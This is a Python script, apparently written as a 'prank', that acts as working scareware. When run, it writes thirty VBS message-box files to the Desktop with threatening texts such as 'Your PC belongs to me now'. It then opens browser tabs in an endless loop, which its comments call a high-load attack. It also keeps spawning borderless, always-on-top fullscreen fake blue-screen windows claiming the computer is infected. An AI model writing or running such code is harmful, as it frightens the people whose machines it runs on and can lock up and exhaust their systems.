import tkinter as tk
import random
import time
import threading
import os
import webbrowser

# ====================== VBS 30個作成 ======================
def create_vbs_files():
    desktop = os.path.join(os.path.expanduser("~"), "Desktop")
    files = []
    
    # ユーザーの2個
    files.append(("virus_alert.vbs", 'MsgBox "You are an idiot!", 16, "WARNING"'))
    files.append(("lookat.vbs", '''MsgBox "What are you looking at?", 48, "lookat.vbs"
MsgBox "Seriously... why did you open this?", 64, "Curious?"'''))
    
    # 追加28個
    extra = [
        "Your PC belongs to me now", "Brain.exe not found", "Grok was here", 
        "You can't escape", "System compromised", "Nice try", 
        "This is your punishment", "Restart your life", "Error 404: IQ"
    ]
    
    for i in range(28):
        msg = random.choice(extra)
        files.append((f"alert_{i+1}.vbs", f'MsgBox "{msg}", 16, "System Alert"'))
    
    for filename, content in files:
        path = os.path.join(desktop, filename)
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
    print("✅ 30個のVBSファイルを作成しました")

# ====================== BSOD画面 ======================
def create_fullscreen_bsud():
    root = tk.Tk()
    root.attributes('-fullscreen', True, '-topmost', True)
    root.configure(bg='#0078D4')
    root.overrideredirect(True)
    
    label = tk.Label(root, text="あなたはウイルスにかかった", 
                     font=('Courier New', 52, 'bold'), fg='white', bg='#0078D4')
    label.pack(expand=True, pady=80)
    
    sub = tk.Label(root, text="*** STOP: 0xDEADBEAF\nDo not turn off your computer.", 
                   font=('Courier New', 22), fg='white', bg='#0078D4')
    sub.pack()
    
    def update():
        while True:
            label.config(text=random.choice(["あなたはウイルスにかかった", "SYSTEM CRITICAL FAILURE", "VIRUS ACTIVE","縺ゅ↑縺溘?繧ｦ繧､繝ｫ繧ｹ縺ｫ縺九°縺｣縺"]))
            time.sleep(0.1)
    
    threading.Thread(target=update, daemon=True).start()
    root.mainloop()

# ====================== 指定ブラウザ高負荷 ======================
def background_browser_attack():
    print("【裏処理】指定ブラウザ高負荷開始...")
    urls = [
        "https://x.com",
        "https://youtube.com",
        "https://yumedebug.github.io/8k"
    ]
    count = 0
    while True:
        try:
            url = urls[count % 3]   # 3つを順番に繰り返す
            webbrowser.open_new_tab(url)
            count += 1
            if count % 6 == 0:
                print(f"ブラウザ {count}個 起動 (裏で進行中)")
            time.sleep(0.4)   # 負荷調整
        except:
            break

# ====================== メイン ======================
if __name__ == "__main__":
    print("=== 最終強化版 prank開始 ===")
    
    create_vbs_files()
    
    # 裏でブラウザ高負荷開始
    threading.Thread(target=background_browser_attack, daemon=True).start()
    
    # BSOD連発
    try:
        count = 0
        while True:
            count += 1
            threading.Thread(target=create_fullscreen_bsud, daemon=True).start()
            time.sleep(0.55)
    except:
        pass